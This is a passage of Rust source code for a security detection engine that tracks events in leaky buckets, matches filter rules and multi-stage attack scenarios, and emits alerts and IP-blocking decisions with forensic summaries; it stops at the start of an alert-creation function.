//! Leaky Bucket Detection Engine
//! Thread-safe, memory-bounded with LRU eviction for behavioral anomaly detection

use aegis_common::{
    Alert, BehavioralRule, Decision, DecisionAction, DecisionSource, DecisionTarget,
    EventCategory, EventSource, FilterExpression, GroupByKey, ScenarioConfig, ScenarioState, SecurityEvent, Severity,
};
use serde::{Deserialize, Serialize};
use anyhow::Result;
use dashmap::DashMap;
use once_cell::sync::Lazy;
use parking_lot::RwLock;
use smallvec::SmallVec;
use std::collections::{HashMap, VecDeque};
use std::hash::Hash;
use std::net::IpAddr;
use std::sync::atomic::{AtomicU64, AtomicUsize, Ordering};
use std::sync::Arc;
use std::time::{Duration, Instant};
use tokio::sync::mpsc;
use tokio::time::interval;
use tracing::{debug, info, warn};
use uuid::Uuid;

static REGEX_CACHE: Lazy<DashMap<String, Option<regex::Regex>>> = Lazy::new(DashMap::new);

/// Configuration for the leaky bucket engine
#[derive(Debug, Clone)]
pub struct EngineConfig {
    /// Maximum number of buckets to keep in memory
    pub max_buckets: usize,
    /// Default TTL for buckets (seconds)
    pub bucket_ttl: u64,
    /// Cleanup interval (seconds)
    pub cleanup_interval: u64,
    /// Enable LRU eviction when at capacity
    pub enable_lru_eviction: bool,
    /// Maximum events per bucket before forced evaluation
    pub max_events_per_bucket: u64,
}

impl Default for EngineConfig {
    fn default() -> Self {
        Self {
            max_buckets: 100_000,
            bucket_ttl: 3600,       // 1 hour
            cleanup_interval: 300,  // 5 minutes
            enable_lru_eviction: true,
            max_events_per_bucket: 10_000,
        }
    }
}

/// A leaky bucket for rate limiting / anomaly detection
#[derive(Debug, Clone)]
struct LeakyBucket {
    /// Bucket key (grouping values)
    key: BucketKey,
    /// Current water level (event count)
    level: f64,
    /// Capacity (max level before trigger)
    capacity: u64,
    /// Leak rate (events per second)
    leak_speed: f64,
    /// Last update timestamp
    last_update: Instant,
    /// Last access timestamp (for LRU)
    last_access: Instant,
    /// Number of times triggered
    trigger_count: u64,
    /// Events in current window (for distinct counting)
    events: VecDeque<BucketEvent>,
    /// Distinct value tracker
    distinct_tracker: Option<DistinctTracker>,
    /// Rule that owns this bucket
    rule_id: String,
    /// Whether bucket has triggered and is in cooldown
    in_cooldown: bool,
    /// Cooldown until
    cooldown_until: Option<Instant>,
    /// Bounded forensic evidence collected during the current bucket window
    forensics: ForensicSummary,
}

#[derive(Debug, Clone, Default, Serialize, Deserialize)]
struct ForensicSummary {
    sites: HashMap<String, usize>,
    log_paths: HashMap<String, usize>,
    status_codes: HashMap<String, usize>,
    methods: HashMap<String, usize>,
    users: HashMap<String, usize>,
    sample_requests: VecDeque<String>,
    event_count: u64,
    last_snippet: Option<String>,
}

impl ForensicSummary {
    fn bump_map(map: &mut HashMap<String, usize>, key: &str, max_keys: usize) {
        if let Some(cnt) = map.get_mut(key) {
            *cnt += 1;
        } else if map.len() < max_keys {
            map.insert(key.to_string(), 1);
        }
    }

    fn format_top(map: &HashMap<String, usize>, limit: usize) -> String {
        let mut items: Vec<(&String, &usize)> = map.iter().collect();
        items.sort_by(|a, b| b.1.cmp(a.1).then_with(|| a.0.cmp(b.0)));
        if items.len() == 1 && *items[0].1 == 1 {
            return items[0].0.clone();
        }
        items
            .into_iter()
            .take(limit)
            .map(|(k, v)| {
                if map.len() == 1 && *v > 0 {
                    format!("{} ({})", k, v)
                } else {
                    format!("{} ({})", k, v)
                }
            })
            .collect::<Vec<_>>()
            .join(", ")
    }

    fn format_site_summary(map: &HashMap<String, usize>) -> String {
        let mut items: Vec<(&String, &usize)> = map.iter().collect();
        items.sort_by(|a, b| b.1.cmp(a.1).then_with(|| a.0.cmp(b.0)));
        items
            .into_iter()
            .take(3)
            .map(|(k, _)| k.as_str())
            .collect::<Vec<_>>()
            .join(", ")
    }

    fn truncate(s: &str, max_chars: usize) -> String {
        if s.chars().count() <= max_chars {
            return s.to_string();
        }
        let mut out: String = s.chars().take(max_chars.saturating_sub(3)).collect();
        out.push_str("...");
        out
    }

    fn record_event(&mut self, event: &SecurityEvent) {
        self.event_count += 1;

        if let Some(site) = event
            .extracted
            .service
            .as_deref()
            .or_else(|| event.extracted.tags.get("site").map(String::as_str))
            .filter(|s| !s.is_empty())
        {
            Self::bump_map(&mut self.sites, site, 20);
        }

        let source_path = match &event.source {
            EventSource::File { path, .. } => Some(path.as_str()),
            EventSource::Filesystem { path, .. } => Some(path.as_str()),
            EventSource::Http { .. } => Some("inline-waf"),
            _ => event.extracted.tags.get("log_path").map(String::as_str),
        };
        if let Some(lp) = source_path.filter(|s| !s.is_empty()) {
            Self::bump_map(&mut self.log_paths, lp, 20);
        }

        if let Some(code) = event.extracted.status_code {
            Self::bump_map(&mut self.status_codes, &code.to_string(), 20);
        }
        if let Some(method) = &event.extracted.method {
            Self::bump_map(&mut self.methods, method, 12);
        }
        if let Some(user) = event.extracted.user_id.as_deref().filter(|u| !u.is_empty()) {
            Self::bump_map(&mut self.users, user, 30);
        }

        let sample = match (&event.extracted.method, &event.extracted.path) {
            (Some(method), Some(path)) => {
                if let Some(code) = event.extracted.status_code {
                    Some(Self::truncate(&format!("{} {} -> {}", method, path, code), 180))
                } else {
                    Some(Self::truncate(&format!("{} {}", method, path), 180))
                }
            }
            (None, Some(path)) => {
                if let aegis_common::EventPayload::FileEvent(fe) = &event.payload {
                    Some(Self::truncate(&format!("{:?} {}", fe.event_type, path), 180))
                } else if let Some(code) = event.extracted.status_code {
                    Some(Self::truncate(&format!("{} -> {}", path, code), 180))
                } else {
                    Some(Self::truncate(path, 180))
                }
            }
            _ => match &event.payload {
                aegis_common::EventPayload::HttpRequest(req) => {
                    Some(Self::truncate(&format!("{} {}", req.method, req.uri), 180))
                }
                aegis_common::EventPayload::Text(line) => {
                    let clean = line.trim();
                    if clean.is_empty() {
                        None
                    } else {
                        Some(Self::truncate(clean, 180))
                    }
                }
                aegis_common::EventPayload::ProcessEvent(p) => {
                    Some(Self::truncate(&format!("{} {}", p.exe, p.args.join(" ")), 180))
                }
                _ => None,
            },
        };

        if let Some(s) = sample {
            self.last_snippet = Some(s.clone());
            if !self.sample_requests.iter().any(|existing| existing == &s) {
                if self.sample_requests.len() >= 10 {
                    self.sample_requests.pop_front();
                }
                self.sample_requests.push_back(s);
            }
        }
    }

    fn to_metadata(&self) -> HashMap<String, String> {
        let mut meta = HashMap::new();
        if !self.sites.is_empty() {
            meta.insert("site".to_string(), Self::format_site_summary(&self.sites));
        }
        if !self.log_paths.is_empty() {
            meta.insert("log_path".to_string(), Self::format_site_summary(&self.log_paths));
        }
        if !self.status_codes.is_empty() {
            meta.insert("status_codes".to_string(), Self::format_top(&self.status_codes, 8));
        }
        if !self.users.is_empty() {
            meta.insert("users".to_string(), Self::format_top(&self.users, 8));
        }
        if !self.sample_requests.is_empty() {
            let samples: Vec<&String> = self.sample_requests.iter().collect();
            if let Ok(json) = serde_json::to_string(&samples) {
                meta.insert("sample_requests".to_string(), json);
            }
        }
        if let Some(last) = &self.last_snippet {
            meta.insert("last_sample".to_string(), last.clone());
        }
        let payload = serde_json::json!({
            "sites": &self.sites,
            "log_paths": &self.log_paths,
            "status_codes": &self.status_codes,
            "methods": &self.methods,
            "users": &self.users,
            "sample_requests": &self.sample_requests,
            "event_count": self.event_count,
        });
        if let Ok(json) = serde_json::to_string(&payload) {
            meta.insert("forensics_json".to_string(), json);
        }
        meta
    }
}

/// Bucket key for grouping
#[derive(Debug, Clone, Hash, Eq, PartialEq)]
struct BucketKey {
    /// Rule ID
    rule_id: String,
    /// Grouping values
    values: SmallVec<[GroupValue; 4]>,
}

/// Group value for bucket key
#[derive(Debug, Clone, Hash, Eq, PartialEq)]
enum GroupValue {
    Ip(IpAddr),
    String(String),
    U64(u64),
    #[allow(dead_code)]
    I64(i64),
}

/// Event stored in bucket for distinct counting
#[derive(Debug, Clone)]
struct BucketEvent {
    timestamp: Instant,
    #[allow(dead_code)]
    distinct_value: Option<String>,
}

/// Distinct value tracker for counting unique values in window
#[derive(Debug, Clone)]
struct DistinctTracker {
    field: String,
    threshold: u64,
    window: Duration,
    values: HashMap<String, Instant>, // value -> last seen
}

/// Bucket evaluation result
#[derive(Debug, Clone)]
pub struct BucketEvaluation {
    pub triggered: bool,
    pub level: f64,
    pub capacity: u64,
    pub leak_speed: f64,
    pub distinct_count: Option<u64>,
    pub should_create_alert: bool,
    pub alert_message: Option<String>,
    pub forensics_metadata: HashMap<String, String>,
}

/// Main detection engine
pub struct DetectionEngine {
    config: EngineConfig,
    /// All active buckets, indexed by key
    buckets: DashMap<BucketKey, LeakyBucket>,
    /// LRU order for eviction (key -> last access time)
    lru_order: Arc<RwLock<VecDeque<BucketKey>>>,
    /// Rules indexed by ID
    rules: Arc<RwLock<HashMap<String, BehavioralRule>>>,
    /// Scenarios (attack chains) indexed by ID
    scenarios: Arc<RwLock<HashMap<String, ScenarioConfig>>>,
    /// Scenario runtime states
    scenario_states: Arc<DashMap<String, ScenarioState>>,
    /// Scenario forensic evidence keyed by "{scenario_id}:{source_ip}"
    scenario_forensics: Arc<DashMap<String, ForensicSummary>>,
    /// Parsers for event normalization
    parsers: Arc<RwLock<HashMap<String, Parser>>>,
    /// Alert sender
    pub alert_tx: mpsc::Sender<Alert>,
    /// Decision sender
    pub decision_tx: mpsc::Sender<Decision>,
    /// Statistics
    stats: Arc<EngineStats>,
    /// Shutdown signal
    shutdown_tx: tokio::sync::broadcast::Sender<()>,
}

/// Engine statistics
#[derive(Debug, Default)]
pub struct EngineStats {
    pub events_processed: AtomicU64,
    pub buckets_created: AtomicU64,
    pub buckets_evicted: AtomicU64,
    pub buckets_expired: AtomicU64,
    pub alerts_generated: AtomicU64,
    pub decisions_created: AtomicU64,
    pub evaluation_count: AtomicU64,
    pub filter_matches: AtomicU64,
    pub filter_rejects: AtomicU64,
    pub errors: AtomicU64,
}

impl EngineStats {
    pub fn snapshot(&self) -> EngineStatsSnapshot {
        EngineStatsSnapshot {
            events_processed: self.events_processed.load(Ordering::Relaxed),
            buckets_created: self.buckets_created.load(Ordering::Relaxed),
            buckets_evicted: self.buckets_evicted.load(Ordering::Relaxed),
            buckets_expired: self.buckets_expired.load(Ordering::Relaxed),
            alerts_generated: self.alerts_generated.load(Ordering::Relaxed),
            decisions_created: self.decisions_created.load(Ordering::Relaxed),
            evaluation_count: self.evaluation_count.load(Ordering::Relaxed),
            filter_matches: self.filter_matches.load(Ordering::Relaxed),
            filter_rejects: self.filter_rejects.load(Ordering::Relaxed),
            errors: self.errors.load(Ordering::Relaxed),
            active_buckets: 0, // Filled in by engine
        }
    }
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct EngineStatsSnapshot {
    pub events_processed: u64,
    pub buckets_created: u64,
    pub buckets_evicted: u64,
    pub buckets_expired: u64,
    pub alerts_generated: u64,
    pub decisions_created: u64,
    pub evaluation_count: u64,
    pub filter_matches: u64,
    pub filter_rejects: u64,
    pub errors: u64,
    pub active_buckets: usize,
}

/// Parser for event normalization
#[derive(Debug, Clone)]
pub struct Parser {
    pub name: String,
    pub patterns: Vec<ParserPattern>,
    pub mappings: HashMap<String, String>,
}

#[derive(Debug, Clone)]
pub struct ParserPattern {
    pub name: String,
    pub regex: regex::Regex,
    pub fields: Vec<String>,
}

impl DetectionEngine {
    /// Create a new detection engine
    pub fn new(
        config: EngineConfig,
        alert_tx: mpsc::Sender<Alert>,
        decision_tx: mpsc::Sender<Decision>,
    ) -> Self {
        let (shutdown_tx, _) = tokio::sync::broadcast::channel(1);

        Self {
            config,
            buckets: DashMap::new(),
            lru_order: Arc::new(RwLock::new(VecDeque::new())),
            rules: Arc::new(RwLock::new(HashMap::new())),
            scenarios: Arc::new(RwLock::new(HashMap::new())),
            scenario_states: Arc::new(DashMap::new()),
            scenario_forensics: Arc::new(DashMap::new()),
            parsers: Arc::new(RwLock::new(HashMap::new())),
            alert_tx,
            decision_tx,
            stats: Arc::new(EngineStats::default()),
            shutdown_tx,
        }
    }

    /// Start the engine background tasks
    pub async fn start(&self) -> Result<()> {
        self.start_cleanup_task().await;
        self.start_lru_maintenance().await;
        info!("Detection engine started with max_buckets={}", self.config.max_buckets);
        Ok(())
    }

    /// List all configured rules
    pub fn list_rules(&self) -> Vec<BehavioralRule> {
        self.rules.read().values().cloned().collect()
    }

    /// Add or update a behavioral rule
    pub fn add_rule(&self, rule: BehavioralRule) {
        let mut rules = self.rules.write();
        rules.insert(rule.id.clone(), rule);
    }

    /// Remove a rule
    pub fn remove_rule(&self, rule_id: &str) {
        let mut rules = self.rules.write();
        rules.remove(rule_id);
        // Clean up buckets for this rule
        self.buckets.retain(|k, _| k.rule_id != rule_id);
    }

    /// Add or update a multi-stage scenario
    pub fn add_scenario(&self, scenario: ScenarioConfig) {
        let mut scenarios = self.scenarios.write();
        scenarios.insert(scenario.id.clone(), scenario);
    }

    /// List all configured multi-stage scenarios
    pub fn list_scenarios(&self) -> Vec<ScenarioConfig> {
        self.scenarios.read().values().cloned().collect()
    }

    /// Clear bucket cooldowns and scenario state for an explicitly unblocked target
    pub fn clear_target_cooldown(&self, target: &DecisionTarget) {
        if let DecisionTarget::Ip { ip } = target {
            let group_val = GroupValue::Ip(*ip);
            for mut entry in self.buckets.iter_mut() {
                if entry.key().values.contains(&group_val) {
                    let bucket = entry.value_mut();
                    bucket.in_cooldown = false;
                    bucket.cooldown_until = None;
                    bucket.level = 0.0;
                    bucket.events.clear();
                    bucket.forensics = ForensicSummary::default();
                    if let Some(ref mut dt) = bucket.distinct_tracker {
                        dt.values.clear();
                    }
                }
            }
            let suffix = format!(":{}", ip);
            self.scenario_states.retain(|k, _| !k.ends_with(&suffix));
            self.scenario_forensics.retain(|k, _| !k.ends_with(&suffix));
        }
    }

    /// Add a parser
    pub fn add_parser(&self, parser: Parser) {
        let mut parsers = self.parsers.write();
        parsers.insert(parser.name.clone(), parser);
    }

    /// List configured parsers
    pub fn list_parsers(&self) -> Vec<Parser> {
        self.parsers.read().values().cloned().collect()
    }

    /// Process a security event through all matching rules
    pub async fn process_event(&self, event: &SecurityEvent) -> Result<Vec<Alert>> {
        self.stats.events_processed.fetch_add(1, Ordering::Relaxed);

        let mut generated_alerts = Vec::new();
        {
            let rules = self.rules.read();

            for rule in rules.values() {
                if !rule.enabled {
                    continue;
                }

                // Check if event matches rule filter
                if !self.matches_filter(event, &rule.filter) {
                    self.stats.filter_rejects.fetch_add(1, Ordering::Relaxed);
                    continue;
                }
                self.stats.filter_matches.fetch_add(1, Ordering::Relaxed);

                // Get or create bucket for this event
                let key = self.build_bucket_key(event, rule);
                let mut bucket = self.get_or_create_bucket(&key, rule);

                // Evaluate bucket
                let evaluation = self.evaluate_bucket(&mut bucket, event, rule);
                self.stats.evaluation_count.fetch_add(1, Ordering::Relaxed);

                if evaluation.triggered {
                    bucket.trigger_count += 1;
                    debug!(
                        rule_id = %bucket.key.rule_id,
                        trigger_count = bucket.trigger_count,
                        level = evaluation.level,
                        "Leaky bucket triggered"
                    );

                    // Generate alert and decisions
                    let mut alert = self.create_alert(event, rule, &evaluation);
                    let mut created_decisions = Vec::with_capacity(rule.actions.len());
                    for action in &rule.actions {
                        if let Some(decision) =
                            self.create_decision(event, rule, action, &evaluation, alert.id)
                        {
                            if alert.decision_id.is_none() {
                                alert.decision_id = Some(decision.id);
                            }
                            created_decisions.push(decision);
                        }
                    }

                    generated_alerts.push(alert.clone());
                    self.stats.alerts_generated.fetch_add(1, Ordering::Relaxed);

                    // Send alert
                    if let Err(e) = self.alert_tx.try_send(alert) {
                        warn!("Failed to send alert: {}", e);
                    }

                    // Send decisions
                    for decision in created_decisions {
                        if let Err(e) = self.decision_tx.try_send(decision) {
                            warn!("Failed to send decision: {}", e);
                        } else {
                            self.stats.decisions_created.fetch_add(1, Ordering::Relaxed);
                        }
                    }

                    // Mark bucket as in cooldown
                    bucket.in_cooldown = true;
                    bucket.cooldown_until = Some(Instant::now() + Duration::from_secs(60)); // 1 min cooldown
                }
            }
        }

        // Process scenarios (attack chains)
        self.process_scenarios(event).await?;

        Ok(generated_alerts)
    }

    fn get_field_value(&self, event: &SecurityEvent, field: &str) -> Option<serde_json::Value> {
        let value = match field {
            "source_ip" => event.extracted.source_ip.map(|ip| ip.to_string()),
            "dest_ip" => event.extracted.dest_ip.map(|ip| ip.to_string()),
            "user_id" => event.extracted.user_id.clone(),
            "session_id" => event.extracted.session_id.clone(),
            "request_id" => event.extracted.request_id.clone(),
            "path" => event.extracted.path.clone(),
            "method" => event.extracted.method.clone(),
            "service" => event.extracted.service.clone(),
            "container_id" => event.extracted.container_id.clone(),
            "status_code" => return event.extracted.status_code.map(|v| serde_json::Value::from(v)),
            "pid" => return event.extracted.pid.map(serde_json::Value::from),
            "category" => Some(format!("{:?}", event.category)),
            "message" | "raw" => match &event.payload {
                aegis_common::EventPayload::Text(s) => Some(s.clone()),
                aegis_common::EventPayload::Structured(v) => Some(v.to_string()),
                aegis_common::EventPayload::Syslog { message, .. } => Some(message.clone()),
                aegis_common::EventPayload::ProcessEvent(p) => {
                    Some(format!("{} {}", p.exe, p.args.join(" ")))
                }
                aegis_common::EventPayload::FileEvent(f) => Some(f.path.clone()),
                _ => None,
            },
            "process_exe" => match &event.payload {
                aegis_common::EventPayload::ProcessEvent(p) => Some(p.exe.clone()),
                _ => None,
            },
            "uri" => match &event.payload {
                aegis_common::EventPayload::HttpRequest(req) => Some(req.uri.clone()),
                _ => event.extracted.path.clone(),
            },
            "body" => match &event.payload {
                aegis_common::EventPayload::HttpRequest(req) => req
                    .body
                    .as_ref()
                    .and_then(|b| String::from_utf8(b.clone()).ok()),
                _ => None,
            },
            "dest_port" => match &event.payload {
                aegis_common::EventPayload::NetworkEvent(n) => Some(n.dst_port.to_string()),
                _ => None,
            },
            _ => event.extracted.tags.get(field).cloned(),
        };
        value.map(serde_json::Value::String)
    }

    /// Check if event matches filter expression
    fn matches_filter(&self, event: &SecurityEvent, filter: &FilterExpression) -> bool {
        match filter {
            FilterExpression::Always => true,
            FilterExpression::Category(cat) => event.category == *cat,
            FilterExpression::SourceType(source_type) => {
                matches!(&event.source, EventSource::Custom { name } if name == source_type)
                    || format!("{:?}", event.source).starts_with(source_type)
            }
            FilterExpression::Equals { field, value } => {
                self.get_field_value(event, field) == Some(value.clone())
            }
            FilterExpression::Contains { field, value } => {
                self.get_field_value(event, field)
                    .map(|v| match v.as_str() {
                        Some(s) => s.contains(value),
                        None => v.to_string().contains(value),
                    })
                    .unwrap_or(false)
            }
            FilterExpression::Regex { field, pattern } => {
                self.get_field_value(event, field)
                    .map(|v| {
                        let text = match v.as_str() {
                            Some(s) => s.to_string(),
                            None => v.to_string(),
                        };
                        if let Some(entry) = REGEX_CACHE.get(pattern) {
                            return entry.value().as_ref().map_or(false, |re| re.is_match(&text));
                        }
                        let compiled = regex::Regex::new(pattern).ok();
                        let matched = compiled.as_ref().map_or(false, |re| re.is_match(&text));
                        if REGEX_CACHE.len() < 1024 {
                            REGEX_CACHE.insert(pattern.clone(), compiled);
                        }
                        matched
                    })
                    .unwrap_or(false)
            }
            FilterExpression::Range { field, min, max } => {
                self.get_field_value(event, field)
                    .and_then(|v| v.as_f64())
                    .map(|n| n >= *min && n <= *max)
                    .unwrap_or(false)
            }
            FilterExpression::CidrContains { field, cidr } => {
                self.get_field_value(event, field)
                    .and_then(|v| v.to_string().parse::<IpAddr>().ok())
                    .and_then(|ip| cidr.parse::<ipnet::IpNet>().ok().map(|net| net.contains(&ip)))
                    .unwrap_or(false)
            }
            FilterExpression::And(exprs) => exprs.iter().all(|e| self.matches_filter(event, e)),
            FilterExpression::Or(exprs) => exprs.iter().any(|e| self.matches_filter(event, e)),
            FilterExpression::Not(expr) => !self.matches_filter(event, expr),
            FilterExpression::Custom(_) => true, // Would need expression evaluator
        }
    }

    /// Process scenarios (attack chains) for an event
    async fn process_scenarios(&self, event: &SecurityEvent) -> Result<()> {
        let Some(source_ip) = event.extracted.source_ip else {
            return Ok(());
        };

        let active_scenarios: Vec<ScenarioConfig> = self
            .scenarios
            .read()
            .values()
            .filter(|s| s.enabled)
            .cloned()
            .collect();

        for scenario in active_scenarios {
            let scenario_key = format!("{}:{}", scenario.id, source_ip);
            let mut state_ref = self
                .scenario_states
                .entry(scenario_key.clone())
                .or_insert_with(|| ScenarioState {
                    config: scenario.clone(),
                    completed_stages: HashMap::new(),
                    started_at: chrono::Utc::now(),
                    triggered: false,
                });

            let now = chrono::Utc::now();
            let expired = {
                let state = state_ref.value();
                if state.triggered {
                    continue;
                }
                let elapsed = now.signed_duration_since(state.started_at).num_seconds().max(0) as u64;
                elapsed > scenario.window
            };

            if expired {
                drop(state_ref);
                self.scenario_states.remove(&scenario_key);
                self.scenario_forensics.remove(&scenario_key);
                state_ref = self
                    .scenario_states
                    .entry(scenario_key.clone())
                    .or_insert_with(|| ScenarioState {
                        config: scenario.clone(),
                        completed_stages: HashMap::new(),
                        started_at: now,
                        triggered: false,
                    });
            }

            let mut stage_hit = false;
            let mut triggered_now = false;
            {
                let state = state_ref.value_mut();
                let rules = self.rules.read();

                for stage in &scenario.stages {
                    if state.completed_stages.contains_key(&stage.name) {
                        continue;
                    }

                    let stage_matched = stage.rule_id.split('|').any(|rid| {
                        let rid = rid.trim();
                        rules
                            .get(rid)
                            .map(|rule| self.matches_filter(event, &rule.filter))
                            .unwrap_or(false)
                    });

                    if !stage_matched {
                        continue;
                    }

                    let prereqs_met = stage.requires.iter().all(|req| {
                        state
                            .completed_stages
                            .get(req)
                            .map(|ts| {
                                let age = now.signed_duration_since(*ts).num_seconds().max(0) as u64;
                                age <= stage.window
                            })
                            .unwrap_or(false)
                    });

                    if prereqs_met {
                        stage_hit = true;
                        if state.completed_stages.is_empty() {
                            state.started_at = now;
                        }
                        state.completed_stages.insert(stage.name.clone(), now);

                        if scenario
                            .stages
                            .iter()
                            .all(|s| state.completed_stages.contains_key(&s.name))
                            && !state.triggered
                        {
                            state.triggered = true;
                            triggered_now = true;
                        }
                    }
                }
            }
            drop(state_ref);

            if stage_hit {
                self.scenario_forensics
                    .entry(scenario_key.clone())
                    .or_default()
                    .record_event(event);
            }

            if triggered_now {
                let alert_id = Uuid::new_v4();
                let mut first_decision_id = None;
                let mut pending_decisions = Vec::with_capacity(scenario.actions.len());
                let forensic_meta = self
                    .scenario_forensics
                    .get(&scenario_key)
                    .map(|f| f.to_metadata())
                    .unwrap_or_default();
                let mut alert_metadata = scenario.metadata.clone();
                alert_metadata.extend(forensic_meta.clone());

                for action in &scenario.actions {
                    let decision = Decision {
                        id: Uuid::new_v4(),
                        alert_id,
                        created_at: now,
                        expires_at: scenario
                            .duration
                            .map(|d| now + chrono::Duration::seconds(d as i64)),
                        action: *action,
                        scope: aegis_common::DecisionScope::Ip,
                        target: DecisionTarget::Ip { ip: source_ip },
                        reason: format!("Multi-stage scenario '{}' completed", scenario.name),
                        rule_id: scenario.id.clone(),
                        source: aegis_common::DecisionSource::Local,
                        enforced: false,
                        enforcement_results: HashMap::new(),
                        metadata: forensic_meta.clone(),
                    };
                    if first_decision_id.is_none() {
                        first_decision_id = Some(decision.id);
                    }
                    pending_decisions.push(decision);
                }

                let alert = Alert {
                    id: alert_id,
                    timestamp: now,
                    rule_id: scenario.id.clone(),
                    rule_name: scenario.name.clone(),
                    severity: Severity::Critical,
                    category: event.category,
                    source_ip: Some(source_ip),
                    dest_ip: event.extracted.dest_ip,
                    message: format!(
                        "Multi-stage kill chain '{}' completed by {}",
                        scenario.name, source_ip
                    ),
                    events: vec![event.id],
                    metadata: alert_metadata,
                    decision_id: first_decision_id,
                };

                self.stats.alerts_generated.fetch_add(1, Ordering::Relaxed);
                let _ = self.alert_tx.try_send(alert);

                for decision in pending_decisions {
                    if let Err(e) = self.decision_tx.try_send(decision) {
                        warn!("Failed to send scenario decision: {}", e);
                    } else {
                        self.stats.decisions_created.fetch_add(1, Ordering::Relaxed);
                    }
                }
            }
        }
        Ok(())
    }

    /// Build bucket key from event and rule grouping
    fn build_bucket_key(&self, event: &SecurityEvent, rule: &BehavioralRule) -> BucketKey {
        let mut values = SmallVec::new();

        for group_by in &rule.group_by {
            let value = match group_by {
                GroupByKey::SourceIp => event.extracted.source_ip.map(GroupValue::Ip),
                GroupByKey::DestIp => event.extracted.dest_ip.map(GroupValue::Ip),
                GroupByKey::UserId => event.extracted.user_id.clone().map(GroupValue::String),
                GroupByKey::SessionId => event.extracted.session_id.clone().map(GroupValue::String),
                GroupByKey::Service => event.extracted.service.clone().map(GroupValue::String),
                GroupByKey::Path => event.extracted.path.clone().map(GroupValue::String),
                GroupByKey::Method => event.extracted.method.clone().map(GroupValue::String),
                GroupByKey::ContainerId => event.extracted.container_id.clone().map(GroupValue::String),
                GroupByKey::ProcessExe => None, // Would need from process event
                GroupByKey::Asn => event.enrichment.as_ref().and_then(|e| e.asn).map(|asn| GroupValue::U64(asn as u64)),
                GroupByKey::Country => event.enrichment.as_ref().and_then(|e| e.country.clone()).map(GroupValue::String),
                GroupByKey::Custom(field) => event.extracted.tags.get(field).cloned().map(GroupValue::String),
            };

            if let Some(v) = value {
                values.push(v);
            }
        }

        BucketKey {
            rule_id: rule.id.clone(),
            values,
        }
    }

    /// Get or create bucket for key
    fn get_or_create_bucket(&self, key: &BucketKey, rule: &BehavioralRule) -> dashmap::mapref::one::RefMut<'_, BucketKey, LeakyBucket> {
        // Try to get existing bucket
        if let Some(bucket) = self.buckets.get_mut(key) {
            // Update LRU
            self.update_lru(key);
            return bucket;
        }

        // Check capacity and evict if needed
        if self.buckets.len() >= self.config.max_buckets && self.config.enable_lru_eviction {
            self.evict_lru();
        }

        // Create new bucket
        let distinct_tracker = rule.distinct.as_ref().map(|d| DistinctTracker {
            field: d.field.clone(),
            threshold: d.threshold,
            window: Duration::from_secs(d.window),
            values: HashMap::new(),
        });

        let bucket = LeakyBucket {
            key: key.clone(),
            level: 0.0,
            capacity: rule.capacity,
            leak_speed: rule.leak_speed,
            last_update: Instant::now(),
            last_access: Instant::now(),
            trigger_count: 0,
            events: VecDeque::new(),
            distinct_tracker,
            rule_id: rule.id.clone(),
            in_cooldown: false,
            cooldown_until: None,
            forensics: ForensicSummary::default(),
        };

        self.buckets.insert(key.clone(), bucket);
        self.update_lru(key);
        self.stats.buckets_created.fetch_add(1, Ordering::Relaxed);

        self.buckets.get_mut(key).unwrap()
    }

    /// Evaluate bucket with new event
    fn evaluate_bucket(&self, bucket: &mut LeakyBucket, event: &SecurityEvent, rule: &BehavioralRule) -> BucketEvaluation {
        let now = Instant::now();

        // Leak the bucket
        let elapsed = now.duration_since(bucket.last_update).as_secs_f64();
        bucket.level = (bucket.level - bucket.leak_speed * elapsed).max(0.0);
        bucket.last_update = now;

        // Check cooldown
        if bucket.in_cooldown {
            if bucket.cooldown_until.map_or(false, |until| now >= until) {
                bucket.in_cooldown = false;
                bucket.cooldown_until = None;
                bucket.forensics = ForensicSummary::default();
            } else {
                return BucketEvaluation {
                    triggered: false,
                    level: bucket.level,
                    capacity: bucket.capacity,
                    leak_speed: bucket.leak_speed,
                    distinct_count: None,
                    should_create_alert: false,
                    alert_message: None,
                    forensics_metadata: HashMap::new(),
                };
            }
        }

        // Add event & capture forensic context
        bucket.level += 1.0;
        bucket.forensics.record_event(event);
        bucket.events.push_back(BucketEvent {
            timestamp: now,
            distinct_value: None, // Will be set if distinct tracking enabled
        });

        // Trim old events
        let window = Duration::from_secs(rule.leak_speed.recip().max(1.0) as u64 * 2);
        while let Some(front) = bucket.events.front() {
            if now.duration_since(front.timestamp) > window {
                bucket.events.pop_front();
            } else {
                break;
            }
        }
        while bucket.events.len() > self.config.max_events_per_bucket as usize {
            bucket.events.pop_front();
        }

        // Track distinct values if configured
        let mut distinct_count = None;
        if let Some(ref mut tracker) = bucket.distinct_tracker {
            // Extract distinct value from event
            let distinct_value = self.extract_distinct_value(event, &tracker.field);
            if let Some(val) = distinct_value {
                tracker.values.insert(val.clone(), now);
                bucket.events.back_mut().unwrap().distinct_value = Some(val);
            }

            // Clean old distinct values
            tracker.values.retain(|_, ts| now.duration_since(*ts) <= tracker.window);
            distinct_count = Some(tracker.values.len() as u64);

            // Check distinct threshold
            if tracker.values.len() as u64 >= tracker.threshold {
                return BucketEvaluation {
                    triggered: true,
                    level: bucket.level,
                    capacity: bucket.capacity,
                    leak_speed: bucket.leak_speed,
                    distinct_count,
                    should_create_alert: true,
                    alert_message: Some(format!("Distinct {} threshold exceeded: {} >= {}", tracker.field, tracker.values.len(), tracker.threshold)),
                    forensics_metadata: bucket.forensics.to_metadata(),
                };
            }
        }

        // Check capacity trigger (small epsilon tolerates sub-second leak between burst events)
        const TRIGGER_EPSILON: f64 = 0.02;
        let triggered = bucket.level + TRIGGER_EPSILON >= bucket.capacity as f64;

        BucketEvaluation {
            triggered,
            level: bucket.level,
            capacity: bucket.capacity,
            leak_speed: bucket.leak_speed,
            distinct_count,
            should_create_alert: triggered,
            alert_message: if triggered {
                Some(format!("Leaky bucket triggered: level {:.0} >= capacity {}", bucket.level, bucket.capacity))
            } else {
                None
            },
            forensics_metadata: if triggered {
                bucket.forensics.to_metadata()
            } else {
                HashMap::new()
            },
        }
    }

    /// Extract distinct value from event
    fn extract_distinct_value(&self, event: &SecurityEvent, field: &str) -> Option<String> {
        match field {
            "source_ip" => event.extracted.source_ip.map(|ip| ip.to_string()),
            "dest_ip" => event.extracted.dest_ip.map(|ip| ip.to_string()),
            "user_id" => event.extracted.user_id.clone(),
            "session_id" => event.extracted.session_id.clone(),
            "path" => event.extracted.path.clone(),
            "method" => event.extracted.method.clone(),
            "container_id" => event.extracted.container_id.clone(),
            _ => event.extracted.tags.get(field).cloned(),
        }
    }

    /// Create alert from evaluation
